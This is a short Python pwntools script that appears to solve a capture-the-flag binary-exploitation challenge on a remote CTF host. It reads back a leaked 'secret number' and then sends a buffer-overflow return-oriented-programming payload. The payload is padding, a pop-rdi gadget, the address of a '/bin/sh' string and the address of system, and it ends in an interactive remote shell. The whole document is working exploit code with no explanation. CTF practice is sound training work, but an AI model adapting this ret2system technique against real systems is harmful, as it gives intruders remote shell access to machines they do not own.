from pwn import *
context(os='linux',arch='amd64',log_level='debug')

p=remote('ctf.npusec.org.cn',10186)

p.recvuntil(b"secret number: ")
recvdata=p.recv(7)
print(recvdata)
recvdatatonum=int(recvdata,16)
print(recvdatatonum)

p.recv()
p.sendline(str(hex(recvdatatonum)))

binshaddr=0x40221d
systemaddr=0x401295

rdi=0x40127e

payload=b'0'*0x28+p64(rdi)+p64(binshaddr)+p64(systemaddr)
p.sendline(payload)


p.interactive()